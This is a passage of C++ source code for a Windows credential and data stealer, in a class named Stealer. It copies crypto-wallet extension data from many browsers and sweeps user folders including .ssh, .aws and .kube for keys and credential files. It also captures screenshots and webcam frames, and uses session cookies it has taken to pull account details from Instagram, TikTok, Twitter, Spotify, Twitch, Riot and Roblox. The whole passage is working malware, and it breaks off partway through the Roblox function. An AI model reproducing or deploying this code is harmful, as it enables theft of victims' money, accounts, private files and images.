    std::vector<std::wstring> candidates = {
        join_path(p.userprofile, L"Growtopia\\save.dat"),
        join_path(p.appdata_local, L"Growtopia\\save.dat"),
        join_path(p.appdata_roaming, L"Growtopia\\save.dat"),
        join_path(p.userprofile, L"Documents\\Growtopia\\save.dat"),
    };
    for (const auto& save_dat : candidates) {
        if (!file_exists(save_dat)) continue;
        std::wstring dest = join_path(staging_dir, L"Growtopia");
        ensure_directory(dest);
        copy_file_to(save_dat, join_path(dest, L"save.dat"));
        break;
    }
}

void Stealer::collect_sys_commands() {
    Paths p;
    struct Command { const wchar_t* exe; const wchar_t* args; const wchar_t* out; };
    const Command commands[] = {
        {L"systeminfo.exe", L"", L"systeminfo.txt"},
        {L"netstat.exe", L"-ano", L"netstat.txt"},
        {L"arp.exe", L"-a", L"arp.txt"},
    };
    for (const auto& c : commands) {
        std::wstring tmp = join_path(p.temp, L"sc_" + rand_hex(8) + L".txt");
        std::wstring exe = join_path(p.system32, c.exe);
        run_capture(exe, c.args, tmp, 20000);
        std::string raw = read_file_bytes(tmp, 16ULL * 1024 * 1024);
        DeleteFileW(tmp.c_str());
        if (raw.empty()) continue;
        std::string text = oem_to_utf8(raw);
        write_bytes_file(join_path(staging_dir, c.out), text);
    }
}

// ===== crypto wallet extension data =====

void Stealer::collect_crypto_extensions() {
    Paths p;
    struct Wallet { const wchar_t* name; const wchar_t* ext_id; };
    const Wallet wallets[] = {
        {L"MetaMask", L"nkbihfbeogaeaoehlefnkodbefgpgknn"},
        {L"Binance", L"fhbohimaelbohpjbbldcngcnapndodjp"},
        {L"Phantom", L"bfnaelmomeimhlpmgjnjophhpkkoljpa"},
        {L"Coinbase", L"hnfanknocfeofbddgcijnmhnfnkdnaad"},
        {L"Tonkeeper", L"omaabbefbmiijedngplfjmnoeflhjbfl"},
        {L"Ronin", L"fnjhmkhhmkbjkkabndcnnogagogbneoc"},
        {L"TrustWallet", L"egjidjbpglichdkonbcrdjdkffgifihi"},
        {L"BitKeep", L"bibjbkepemmdggobfgahbbafmleacbbc"},
        {L"OKX Wallet", L"mcohilncbfahbmgdjkbpemcciiolgojg"},
        {L"Coin98", L"aeachknmefphepccionboohckhbdclcl"},
        {L"Solflare", L"bhhhlbepdkbapkdnllmofhnjiahkdikf"},
        {L"XDefi", L"hmeobnfnfcmdkdcmlblgagmfpfboieaf"},
        {L"Slope", L"pocmplpaccnhmdokibpbliikokdjbfjn"},
    };
    struct BrowserDir { const wchar_t* name; const wchar_t* sub; bool roaming; };
    const BrowserDir browsers[] = {
        {L"Chrome", L"Google\\Chrome\\User Data", false},
        {L"Chrome Beta", L"Google\\Chrome Beta\\User Data", false},
        {L"Brave", L"BraveSoftware\\Brave-Browser\\User Data", false},
        {L"Edge", L"Microsoft\\Edge\\User Data", false},
        {L"Opera", L"Opera Software\\Opera Stable", true},
        {L"Opera GX", L"Opera Software\\Opera GX Stable", true},
        {L"Vivaldi", L"Vivaldi\\User Data", false},
        {L"Yandex", L"Yandex\\YandexBrowser\\User Data", false},
    };
    int counter = 0;

    for (const auto& br : browsers) {
        std::wstring base = join_path(br.roaming ? p.appdata_roaming : p.appdata_local, br.sub);
        if (!dir_exists(base)) continue;

        std::vector<std::wstring> profiles;
        WIN32_FIND_DATAW fd;
        std::wstring pattern = base + L"\\*";
        HANDLE hFind = FindFirstFileW(pattern.c_str(), &fd);
        if (hFind != INVALID_HANDLE_VALUE) {
            do {
                if (!(fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY)) continue;
                std::wstring pname = fd.cFileName;
                if (pname == L"." || pname == L"..") continue;
                if (pname == L"Default" || pname.rfind(L"Profile ", 0) == 0)
                    profiles.push_back(pname);
            } while (FindNextFileW(hFind, &fd));
            FindClose(hFind);
        }
        if (profiles.empty()) profiles.push_back(L"Default");

        for (const auto& profile : profiles) {
            std::wstring profile_dir = join_path(base, profile);
            bool profile_has_wallet = false;
            for (const auto& w : wallets) {
                struct Source { std::wstring path; const wchar_t* kind; };
                std::vector<Source> sources = {
                    {join_path(join_path(profile_dir, L"Local Extension Settings"), w.ext_id),
                     L"LocalExtensionSettings"},
                    {join_path(join_path(profile_dir, L"Sync Extension Settings"), w.ext_id),
                     L"SyncExtensionSettings"},
                    {join_path(join_path(profile_dir, L"IndexedDB"),
                                std::wstring(L"chrome-extension_") + w.ext_id + L"_0.indexeddb.leveldb"),
                     L"IndexedDB"},
                };
                bool found = false;
                for (const auto& src : sources) {
                    if (!dir_exists(src.path)) continue;
                    counter++;
                    std::wstring dest = join_path(staging_dir,
                        std::wstring(br.name) + L"_" + profile + L"_" + w.name + L"_" +
                        std::to_wstring(counter) + L"\\" + src.kind);
                    ensure_directory(dest);
                    if (copy_dir_recursive(src.path, dest)) found = true;
                }
                if (found) {
                    profile_has_wallet = true;
                    data.session_wallets += std::wstring(br.name) + L" / " + profile +
                                            L" / " + w.name + L"\r\n";
                }
            }
            if (profile_has_wallet) {
                // Local Storage often holds session/extension metadata; include it once.
                std::wstring ls = join_path(profile_dir, L"Local Storage\\leveldb");
                if (dir_exists(ls)) {
                    std::wstring dest = join_path(staging_dir,
                        std::wstring(br.name) + L"_" + profile + L"_LocalStorage");
                    ensure_directory(dest);
                    copy_dir_recursive(ls, dest);
                }
            }
        }
    }
}

// ===== interesting files =====

void Stealer::collect_interesting_files() {
    data.interesting_files_count = 0;
    Paths p;

    const wchar_t* extensions[] = {
        L".txt", L".doc", L".docx", L".xls", L".xlsx", L".ppt", L".pptx",
        L".pdf", L".kdbx", L".ovpn", L".rdp", L".pem", L".ppk", L".ssh",
        L".log", L".cfg", L".conf", L".ini", L".env", L".csv", L".json",
        L".xml", L".ps1", L".bat", L".cmd", L".vbs", L".py", L".js",
        L".php", L".sql", L".db", L".sqlite", L".key", L".asc", L".gpg",
        L".token", L".wallet", L".dat", L".auth", L".cred", L".p12",
        L".pfx", L".crt", L".cer",
    };

    std::vector<std::pair<std::wstring, std::wstring>> search_dirs;
    wchar_t desktop[MAX_PATH] = {0};
    if (SHGetFolderPathW(NULL, CSIDL_DESKTOP, NULL, 0, desktop) == S_OK && desktop[0])
        search_dirs.push_back({desktop, L"Desktop"});
    wchar_t docs[MAX_PATH] = {0};
    if (SHGetFolderPathW(NULL, CSIDL_PERSONAL, NULL, 0, docs) == S_OK && docs[0])
        search_dirs.push_back({docs, L"Documents"});
    search_dirs.push_back({join_path(p.userprofile, L"Downloads"), L"Downloads"});
    search_dirs.push_back({join_path(p.userprofile, L".ssh"), L".ssh"});
    search_dirs.push_back({join_path(p.userprofile, L".aws"), L".aws"});
    search_dirs.push_back({join_path(p.userprofile, L".config"), L".config"});
    search_dirs.push_back({join_path(p.userprofile, L".kube"), L".kube"});
    search_dirs.push_back({join_path(p.userprofile, L".docker"), L".docker"});
    search_dirs.push_back({join_path(p.userprofile, L".gnupg"), L".gnupg"});
    search_dirs.push_back({join_path(p.userprofile, L".azure"), L".azure"});
    search_dirs.push_back({join_path(p.userprofile, L"OneDrive"), L"OneDrive"});
    search_dirs.push_back({join_path(p.appdata_roaming, L""), L"AppDataRoaming"});
    search_dirs.push_back({join_path(p.appdata_local, L""), L"AppDataLocal"});
    search_dirs.push_back({join_path(p.userprofile, L"source"), L"source"});
    search_dirs.push_back({join_path(p.userprofile, L"Projects"), L"Projects"});
    search_dirs.push_back({join_path(p.userprofile, L"dev"), L"dev"});
    search_dirs.push_back({join_path(p.userprofile, L"repos"), L"repos"});

    std::wstring target = join_path(staging_dir, L"Interesting_Files");
    ensure_directory(target);

    std::wstring skip_windows = to_lower_w(p.windows);
    std::wstring skip_pf = to_lower_w(p.program_files);
    std::wstring skip_pf86 = to_lower_w(p.program_files_x86);
    std::wstring skip_staging = to_lower_w(staging_dir);
    std::wstring skip_temp = to_lower_w(p.temp);
    const std::wstring skip_names[] = {
        L"cache", L"code cache", L"gpucache", L"temp", L"temporary internet files",
        L"node_modules", L".git", L"packages", L"microsoft", L"google", L"mozilla",
        L"discord", L"slack", L"steam", L"epicgameslauncher", L"$recycle.bin",
        L"windows", L"program files", L"program files (x86)", L"programdata",
        L"crashdumps", L"webcache", L"inetcache", L"blob_storage",
        L"service worker", L"shadercache", L"dawncache",
    };
    const size_t max_file = 8ULL * 1024 * 1024;
    const size_t max_total = 300ULL * 1024 * 1024;
    size_t total_bytes = 0;

    auto ext_match = [&](const std::wstring& name) -> bool {
        std::wstring lower = to_lower_w(name);
        const wchar_t* ext = wcsrchr(lower.c_str(), L'.');
        if (!ext) return false;
        for (const wchar_t* e : extensions) {
            if (lstrcmpiW(ext, e) == 0) return true;
        }
        return false;
    };

    std::function<void(const std::wstring&, int)> search_dir;
    search_dir = [&](const std::wstring& dir, int depth) {
        if (depth > 5 || total_bytes >= max_total) return;
        std::wstring dl = to_lower_w(dir);
        if (dl.find(skip_windows) == 0 || dl.find(skip_pf) == 0 ||
            dl.find(skip_pf86) == 0 || dl.find(skip_staging) == 0 ||
            dl.find(skip_temp) == 0)
            return;

        WIN32_FIND_DATAW fd;
        std::wstring pattern = join_path(dir, L"*");
        HANDLE hFind = FindFirstFileW(pattern.c_str(), &fd);
        if (hFind == INVALID_HANDLE_VALUE) return;
        do {
            std::wstring name = fd.cFileName;
            if (name == L"." || name == L"..") continue;
            std::wstring full = join_path(dir, name);
            if (fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) {
                if (fd.dwFileAttributes & FILE_ATTRIBUTE_HIDDEN) continue;
                if (fd.dwFileAttributes & FILE_ATTRIBUTE_REPARSE_POINT) continue;
                std::wstring lower = to_lower_w(name);
                bool skip = false;
                for (const auto& sn : skip_names) {
                    if (lower == sn) { skip = true; break; }
                }
                if (!skip) search_dir(full, depth + 1);
            } else {
                if (fd.dwFileAttributes & FILE_ATTRIBUTE_REPARSE_POINT) continue;
                uint64_t fsize = ((uint64_t)fd.nFileSizeHigh << 32) | fd.nFileSizeLow;
                if (fsize == 0 || fsize > max_file) continue;
                if (!ext_match(name)) continue;
                if (total_bytes + fsize > max_total) continue;

                std::wstring dest = join_path(target, name);
                if (file_exists(dest)) {
                    bool placed = false;
                    for (int n = 1; n < 10000; n++) {
                        std::wstring alt = join_path(target,
                            std::to_wstring(n) + L"_" + name);
                        if (!file_exists(alt)) { dest = alt; placed = true; break; }
                    }
                    if (!placed) continue;
                }
                if (CopyFileW(full.c_str(), dest.c_str(), FALSE)) {
                    data.interesting_files_count++;
                    total_bytes += (size_t)fsize;
                }
            }
            if (total_bytes >= max_total) break;
        } while (FindNextFileW(hFind, &fd));
        FindClose(hFind);
    };

    for (auto& d : search_dirs) {
        if (!dir_exists(d.first)) continue;
        search_dir(d.first, 0);
    }
}

// ===== screenshot (virtual screen, DPI-aware, JPEG with BMP fallback) =====

void Stealer::take_screenshot() {
    int x = GetSystemMetrics(SM_XVIRTUALSCREEN);
    int y = GetSystemMetrics(SM_YVIRTUALSCREEN);
    int w = GetSystemMetrics(SM_CXVIRTUALSCREEN);
    int h = GetSystemMetrics(SM_CYVIRTUALSCREEN);
    if (w <= 0 || h <= 0) {
        x = 0; y = 0;
        w = GetSystemMetrics(SM_CXSCREEN);
        h = GetSystemMetrics(SM_CYSCREEN);
    }
    if (w <= 0 || h <= 0 || w > 16384 || h > 16384) return;

    HDC screen = GetDC(NULL);
    if (!screen) return;
    HDC memdc = CreateCompatibleDC(screen);
    if (!memdc) { ReleaseDC(NULL, screen); return; }

    BITMAPINFO bi;
    memset(&bi, 0, sizeof(bi));
    bi.bmiHeader.biSize = sizeof(BITMAPINFOHEADER);
    bi.bmiHeader.biWidth = w;
    bi.bmiHeader.biHeight = -h;
    bi.bmiHeader.biPlanes = 1;
    bi.bmiHeader.biBitCount = 32;
    bi.bmiHeader.biCompression = BI_RGB;
    bi.bmiHeader.biSizeImage = (DWORD)w * (DWORD)h * 4;

    void* bits = NULL;
    HBITMAP hDib = CreateDIBSection(memdc, &bi, DIB_RGB_COLORS, &bits, NULL, 0);
    if (hDib && bits) {
        HGDIOBJ old = SelectObject(memdc, hDib);
        BitBlt(memdc, 0, 0, w, h, screen, x, y, SRCCOPY);
        SelectObject(memdc, old);

        std::wstring jpg_path = join_path(staging_dir, L"screenshot.jpg");
        std::wstring bmp_path = join_path(staging_dir, L"screenshot.bmp");
        bool saved = save_jpeg_from_bitmap(hDib, jpg_path, 80);
        if (!saved) {
            BITMAPFILEHEADER bf;
            memset(&bf, 0, sizeof(bf));
            bf.bfType = 0x4D42;
            DWORD bmp_size = bi.bmiHeader.biSizeImage;
            DWORD header_size = sizeof(bf) + sizeof(BITMAPINFOHEADER);
            bf.bfSize = header_size + bmp_size;
            bf.bfOffBits = header_size;
            HANDLE hFile = CreateFileW(bmp_path.c_str(), GENERIC_WRITE, 0, NULL,
                                       CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
            if (hFile != INVALID_HANDLE_VALUE) {
                DWORD written;
                WriteFile(hFile, &bf, sizeof(bf), &written, NULL);
                WriteFile(hFile, &bi.bmiHeader, sizeof(BITMAPINFOHEADER), &written, NULL);
                WriteFile(hFile, bits, bmp_size, &written, NULL);
                CloseHandle(hFile);
            }
        }
        DeleteObject(hDib);
    }
    DeleteDC(memdc);
    ReleaseDC(NULL, screen);
    data.has_screenshot = file_exists(join_path(staging_dir, L"screenshot.jpg")) ||
                          file_exists(join_path(staging_dir, L"screenshot.bmp"));
}

// ===== webcam (best effort, VfW) =====

void Stealer::take_webcam() {
    data.has_webcam = false;
    HMODULE avi = LoadLibraryW(L"avicap32.dll");
    if (!avi) return;
    typedef HWND (WINAPI *cap_create_t)(LPCWSTR, DWORD, int, int, int, int, HWND, int);
    typedef BOOL (WINAPI *cap_driver_connect_t)(HWND, int);
    typedef BOOL (WINAPI *cap_grab_frame_t)(HWND);
    typedef BOOL (WINAPI *cap_file_save_dib_t)(HWND, LPCWSTR);
    typedef BOOL (WINAPI *cap_driver_disconnect_t)(HWND);
    auto create = (cap_create_t)GetProcAddress(avi, "capCreateCaptureWindowW");
    auto connect = (cap_driver_connect_t)GetProcAddress(avi, "capDriverConnect");
    auto grab = (cap_grab_frame_t)GetProcAddress(avi, "capGrabFrame");
    auto save = (cap_file_save_dib_t)GetProcAddress(avi, "capFileSaveDIB");
    auto disconnect = (cap_driver_disconnect_t)GetProcAddress(avi, "capDriverDisconnect");
    if (!create || !connect || !grab || !save || !disconnect) {
        FreeLibrary(avi);
        return;
    }
    HWND hwnd = create(L"cap", WS_POPUP, -32000, -32000, 640, 480, NULL, 0);
    if (!hwnd) { FreeLibrary(avi); return; }
    if (connect(hwnd, 0)) {
        MSG msg;
        DWORD start = GetTickCount();
        while (GetTickCount() - start < 1200) {
            while (PeekMessageW(&msg, NULL, 0, 0, PM_REMOVE)) {
                TranslateMessage(&msg);
                DispatchMessageW(&msg);
            }
            Sleep(20);
        }
        grab(hwnd);
        start = GetTickCount();
        while (GetTickCount() - start < 600) {
            while (PeekMessageW(&msg, NULL, 0, 0, PM_REMOVE)) {
                TranslateMessage(&msg);
                DispatchMessageW(&msg);
            }
            Sleep(20);
        }
        std::wstring path = join_path(staging_dir, L"webcam.bmp");
        if (save(hwnd, path.c_str())) data.has_webcam = file_exists(path);
        disconnect(hwnd);
    }
    DestroyWindow(hwnd);
    FreeLibrary(avi);
}

// ===== HTTP helpers for sessions =====

static std::string build_headers(const std::string& cookie, const std::string& extra = "") {
    std::string h;
    if (!cookie.empty()) h += "Cookie: " + cookie + "\r\n";
    h += "Accept: */*\r\n";
    h += extra;
    return h;
}

// ===== session stealers =====

void Stealer::steal_instagram() {
    std::string sid = find_cookie("instagram", "sessionid");
    if (sid.empty()) return;
    std::string headers = build_headers("sessionid=" + sid,
        "X-IG-App-ID: 936619743392459\r\nX-Requested-With: XMLHttpRequest\r\n"
        "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
        "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36\r\n");
    std::wstring hw = s2ws(headers);
    std::string resp = http_get_body(L"i.instagram.com", L"/api/v1/accounts/current_user/?edit=true",
                                     hw, true, 12000);
    if (resp.empty())
        resp = http_get_body(L"www.instagram.com", L"/api/v1/accounts/current_user/?edit=true",
                             hw, true, 12000);
    if (resp.empty()) return;
    Json root = Json::parse(resp);
    if (!root.valid) return;
    std::string uname = json_deep_string(root, {"username"});
    std::string full = json_deep_string(root, {"full_name"});
    std::string bio = json_deep_string(root, {"biography"});
    std::string followers = json_deep_string(root, {"follower_count", "edge_followed_by"});
    std::string following = json_deep_string(root, {"following_count", "edge_follow"});
    std::string priv = json_deep_string(root, {"is_private"});
    std::string ver = json_deep_string(root, {"is_verified"});
    std::string email = json_deep_string(root, {"email"});
    std::string phone = json_deep_string(root, {"phone_number"});
    if (uname.empty() && full.empty() && email.empty() && phone.empty()) return;

    std::wstring out = L"=== Instagram ===\r\n";
    if (!uname.empty()) out += L"Username: " + s2ws(uname) + L"\r\n";
    if (!full.empty()) out += L"Full Name: " + s2ws(full) + L"\r\n";
    if (!bio.empty()) out += L"Bio: " + s2ws(bio) + L"\r\n";
    if (!followers.empty()) out += L"Followers: " + s2ws(followers) + L"\r\n";
    if (!following.empty()) out += L"Following: " + s2ws(following) + L"\r\n";
    if (!email.empty()) out += L"Email: " + s2ws(email) + L"\r\n";
    if (!phone.empty()) out += L"Phone: " + s2ws(phone) + L"\r\n";
    if (!priv.empty()) out += L"Private: " + s2ws(priv) + L"\r\n";
    if (!ver.empty()) out += L"Verified: " + s2ws(ver) + L"\r\n";
    out += L"\r\n";
    data.session_apps += out;
    append_utf8_file(join_path(staging_dir, L"instagram.txt"), out);
}

void Stealer::steal_tiktok() {
    std::string sid = find_cookie("tiktok", "sessionid");
    if (sid.empty()) return;
    std::string headers = build_headers("sessionid=" + sid,
        "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
        "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36\r\n");
    std::wstring hw = s2ws(headers);
    std::string resp = http_get_body(L"www.tiktok.com", L"/passport/auth/user/info/", hw, true, 12000);
    if (resp.empty())
        resp = http_get_body(L"www.tiktok.com", L"/passport/web/account/info/", hw, true, 12000);
    if (resp.empty()) return;
    Json root = Json::parse(resp);
    if (!root.valid) return;
    std::string uname = json_deep_string(root, {"uniqueId", "unique_id", "username"});
    std::string display = json_deep_string(root, {"nickname", "display_name", "displayName"});
    std::string followers = json_deep_string(root, {"followerCount", "follower_count"});
    std::string following = json_deep_string(root, {"followingCount", "following_count"});
    std::string hearts = json_deep_string(root, {"heartCount", "heart_count", "total_favorited"});
    std::string email = json_deep_string(root, {"email"});
    if (uname.empty() && display.empty()) return;

    std::wstring out = L"=== TikTok ===\r\n";
    if (!uname.empty()) out += L"Username: " + s2ws(uname) + L"\r\n";
    if (!display.empty()) out += L"Display: " + s2ws(display) + L"\r\n";
    if (!followers.empty()) out += L"Followers: " + s2ws(followers) + L"\r\n";
    if (!following.empty()) out += L"Following: " + s2ws(following) + L"\r\n";
    if (!hearts.empty()) out += L"Hearts: " + s2ws(hearts) + L"\r\n";
    if (!email.empty()) out += L"Email: " + s2ws(email) + L"\r\n";
    out += L"\r\n";
    data.session_apps += out;
    append_utf8_file(join_path(staging_dir, L"tiktok.txt"), out);
}

void Stealer::steal_twitter() {
    std::string auth_token = find_cookie("twitter", "auth_token");
    if (auth_token.empty()) auth_token = find_cookie("x.com", "auth_token");
    std::string ct0 = find_cookie("twitter", "ct0");
    if (ct0.empty()) ct0 = find_cookie("x.com", "ct0");
    if (auth_token.empty()) return;

    std::string cookie = "auth_token=" + auth_token;
    if (!ct0.empty()) cookie += "; ct0=" + ct0;
    std::string extra =
        "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
        "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36\r\n"
        "Authorization: Bearer AAAAAAAAAAAAAAAAAAAAANRILgAAAAAAnNwIzUejRCOuH5E6I8xnZz4puTs%3D1Zv7ttfk8LF81IUq16cHjhLTvJu4FA33AGWWjCpTnA\r\n"
        "X-Twitter-Active-User: yes\r\nX-Twitter-Auth-Type: OAuth2Session\r\n";
    if (!ct0.empty()) extra += "X-CSRF-Token: " + ct0 + "\r\n";
    std::wstring hw = s2ws(build_headers(cookie, extra));

    std::string resp = http_get_body(L"api.twitter.com", L"/1.1/account/settings.json", hw, true, 12000);
    if (resp.empty()) resp = http_get_body(L"api.x.com", L"/1.1/account/settings.json", hw, true, 12000);
    if (resp.empty()) return;
    Json root = Json::parse(resp);
    if (!root.valid) return;
    std::string screen = json_deep_string(root, {"screen_name"});
    std::string name = json_deep_string(root, {"name"});
    std::string lang = json_deep_string(root, {"language"});
    if (screen.empty()) return;

    std::string resp2 = http_get_body(L"api.twitter.com", L"/1.1/account/verify_credentials.json", hw, true, 12000);
    Json root2 = Json::parse(resp2);
    std::string fol_count = root2.valid ? json_deep_string(root2, {"followers_count"}) : "";
    std::string fr_count = root2.valid ? json_deep_string(root2, {"friends_count"}) : "";

    std::wstring out = L"=== Twitter/X ===\r\n";
    out += L"Screen Name: " + s2ws(screen) + L"\r\n";
    if (!name.empty()) out += L"Name: " + s2ws(name) + L"\r\n";
    if (!fol_count.empty()) out += L"Followers: " + s2ws(fol_count) + L"\r\n";
    if (!fr_count.empty()) out += L"Following: " + s2ws(fr_count) + L"\r\n";
    if (!lang.empty()) out += L"Language: " + s2ws(lang) + L"\r\n";
    out += L"\r\n";
    data.session_apps += out;
    append_utf8_file(join_path(staging_dir, L"twitter.txt"), out);
}

void Stealer::steal_reddit() {
    std::string session = find_cookie("reddit", "reddit_session");
    if (session.empty()) return;
    std::string headers = build_headers("reddit_session=" + session,
        "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
        "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36\r\n");
    std::string resp = http_get_body(L"www.reddit.com", L"/api/me.json", s2ws(headers), true, 12000);
    if (resp.empty()) return;
    Json root = Json::parse(resp);
    if (!root.valid) return;
    std::string name = json_deep_string(root, {"name"});
    if (name.empty()) return;
    std::string ck = json_deep_string(root, {"comment_karma"});
    std::string lk = json_deep_string(root, {"link_karma"});
    std::string created = json_deep_string(root, {"created_utc"});
    std::string email = json_deep_string(root, {"has_verified_email"});
    std::string gold = json_deep_string(root, {"is_gold"});

    std::wstring out = L"=== Reddit ===\r\n";
    out += L"Username: " + s2ws(name) + L"\r\n";
    if (!ck.empty()) out += L"Comment Karma: " + s2ws(ck) + L"\r\n";
    if (!lk.empty()) out += L"Link Karma: " + s2ws(lk) + L"\r\n";
    if (!created.empty()) out += L"Created: " + s2ws(created) + L"\r\n";
    if (!email.empty()) out += L"Verified Email: " + s2ws(email) + L"\r\n";
    if (!gold.empty()) out += L"Gold: " + s2ws(gold) + L"\r\n";
    out += L"\r\n";
    data.session_apps += out;
    append_utf8_file(join_path(staging_dir, L"reddit.txt"), out);
}

void Stealer::steal_spotify() {
    std::string sp_dc = find_cookie("spotify", "sp_dc");
    if (sp_dc.empty()) return;
    std::string token_headers = build_headers("sp_dc=" + sp_dc,
        "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
        "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36\r\n");
    std::string token_resp = http_get_body(L"open.spotify.com",
        L"/get_access_token?reason=transport&productType=web_player",
        s2ws(token_headers), true, 12000);
    Json troot = Json::parse(token_resp);
    std::string token = troot.valid ? json_deep_string(troot, {"accessToken"}) : "";
    if (token.empty()) return;

    std::string api_headers =
        "Authorization: Bearer " + token + "\r\n"
        "Accept: application/json\r\n"
        "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
        "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36\r\n";
    std::string resp = http_get_body(L"api.spotify.com", L"/v1/me", s2ws(api_headers), true, 12000);
    if (resp.empty()) return;
    Json root = Json::parse(resp);
    if (!root.valid) return;
    std::string display = json_deep_string(root, {"display_name"});
    std::string email = json_deep_string(root, {"email"});
    std::string country = json_deep_string(root, {"country"});
    std::string product = json_deep_string(root, {"product"});
    std::string followers = json_deep_string(root, {"total"});
    if (display.empty() && email.empty()) return;

    std::wstring out = L"=== Spotify ===\r\n";
    if (!display.empty()) out += L"Display Name: " + s2ws(display) + L"\r\n";
    if (!email.empty()) out += L"Email: " + s2ws(email) + L"\r\n";
    if (!country.empty()) out += L"Country: " + s2ws(country) + L"\r\n";
    if (!product.empty()) out += L"Product: " + s2ws(product) + L"\r\n";
    if (!followers.empty()) out += L"Followers: " + s2ws(followers) + L"\r\n";
    out += L"\r\n";
    data.session_apps += out;
    append_utf8_file(join_path(staging_dir, L"spotify.txt"), out);
}

void Stealer::steal_twitch() {
    std::string auth_token = find_cookie("twitch", "auth-token");
    if (auth_token.empty()) return;

    std::string headers =
        "Client-ID: kimne78kx3ncx6brgo4mv6wqi5h1ko\r\n"
        "Authorization: OAuth " + auth_token + "\r\n"
        "Content-Type: application/json\r\n"
        "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
        "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36\r\n";
    std::string body =
        "{\"operationName\":\"CurrentUser\",\"variables\":{},"
        "\"query\":\"query CurrentUser { currentUser { id login displayName email } }\"}";
    std::string resp = http_post_body(L"gql.twitch.tv", L"/gql", s2ws(headers), body, true, 12000);
    if (resp.empty()) {
        std::string h2 =
            "Client-ID: kimne78kx3ncx6brgo4mv6wqi5h1ko\r\n"
            "Authorization: OAuth " + auth_token + "\r\n"
            "Accept: application/json\r\n"
            "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
            "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36\r\n";
        resp = http_get_body(L"api.twitch.tv", L"/helix/users", s2ws(h2), true, 12000);
    }
    if (resp.empty()) return;
    Json root = Json::parse(resp);
    if (!root.valid) return;
    std::string display = json_deep_string(root, {"displayName", "display_name"});
    std::string login = json_deep_string(root, {"login"});
    std::string email = json_deep_string(root, {"email"});
    std::string btype = json_deep_string(root, {"broadcaster_type", "broadcasterType"});
    std::string uid = json_deep_string(root, {"id"});
    if (display.empty() && login.empty()) return;

    std::wstring out = L"=== Twitch ===\r\n";
    if (!display.empty()) out += L"Display: " + s2ws(display) + L"\r\n";
    if (!login.empty()) out += L"Login: " + s2ws(login) + L"\r\n";
    if (!uid.empty()) out += L"ID: " + s2ws(uid) + L"\r\n";
    if (!email.empty()) out += L"Email: " + s2ws(email) + L"\r\n";
    if (!btype.empty()) out += L"Broadcaster: " + s2ws(btype) + L"\r\n";
    out += L"\r\n";
    data.session_apps += out;
    append_utf8_file(join_path(staging_dir, L"twitch.txt"), out);
}

void Stealer::steal_riot() {
    std::string ssid = find_cookie("riotgames", "ssid");
    if (ssid.empty()) ssid = find_cookie("auth.riotgames.com", "ssid");
    if (ssid.empty()) ssid = find_cookie("riotgames", "asid");
    if (ssid.empty()) ssid = find_cookie("auth.riotgames.com", "asid");
    if (ssid.empty()) return;

    std::string headers =
        "Authorization: Bearer " + ssid + "\r\n"
        "Cookie: ssid=" + ssid + "\r\n"
        "Accept: application/json\r\n"
        "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
        "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36\r\n";
    std::string resp = http_get_body(L"auth.riotgames.com", L"/userinfo", s2ws(headers), true, 12000);
    if (resp.empty()) return;
    Json root = Json::parse(resp);
    if (!root.valid) return;
    std::string uname = json_deep_string(root, {"username", "game_name", "gameName"});
    std::string tag = json_deep_string(root, {"tag_line", "tagLine"});
    std::string acct_id = json_deep_string(root, {"acct_id", "account_id"});
    std::string puuid = json_deep_string(root, {"puuid"});
    std::string sub = json_deep_string(root, {"sub"});
    std::string email = json_deep_string(root, {"email"});
    if (uname.empty() && acct_id.empty() && puuid.empty()) return;

    std::wstring out = L"=== Riot Games ===\r\n";
    if (!uname.empty()) {
        out += L"Username: " + s2ws(uname);
        if (!tag.empty()) out += L"#" + s2ws(tag);
        out += L"\r\n";
    }
    if (!acct_id.empty()) out += L"Account ID: " + s2ws(acct_id) + L"\r\n";
    if (!puuid.empty()) out += L"PUUID: " + s2ws(puuid) + L"\r\n";
    if (!sub.empty()) out += L"Sub: " + s2ws(sub) + L"\r\n";
    if (!email.empty()) out += L"Email: " + s2ws(email) + L"\r\n";
    out += L"\r\n";
    data.session_apps += out;
    append_utf8_file(join_path(staging_dir, L"riot.txt"), out);
}

void Stealer::steal_roblox() {
    std::string security = find_cookie("roblox", ".ROBLOSECURITY");
    if (security.empty()) {
        data.roblox_accounts = L"No Roblox cookies found.\r\n";
        write_utf8_file(join_path(staging_dir, L"roblox.txt"), data.roblox_accounts);
        return;
    }
    std::string headers = build_headers(".ROBLOSECURITY=" + security,
        "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
        "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36\r\n");
    std::string resp = http_get_body(L"users.roblox.com", L"/v1/users/authenticated",
                                     s2ws(headers), true, 12000);
    if (resp.empty()) {
        data.roblox_accounts = L"Roblox cookie present but validation failed.\r\n";
        write_utf8_file(join_path(staging_dir, L"roblox.txt"), data.roblox_accounts);
        return;
    }
    Json root = Json::parse(resp);
    if (!root.valid) return;
    std::string name = json_deep_string(root, {"name"});
    std::string display = json_deep_string(root, {"displayName"});
    std::string id = json_deep_string(root, {"id"});
    std::wstring out = L"=== Roblox ===\r\n";
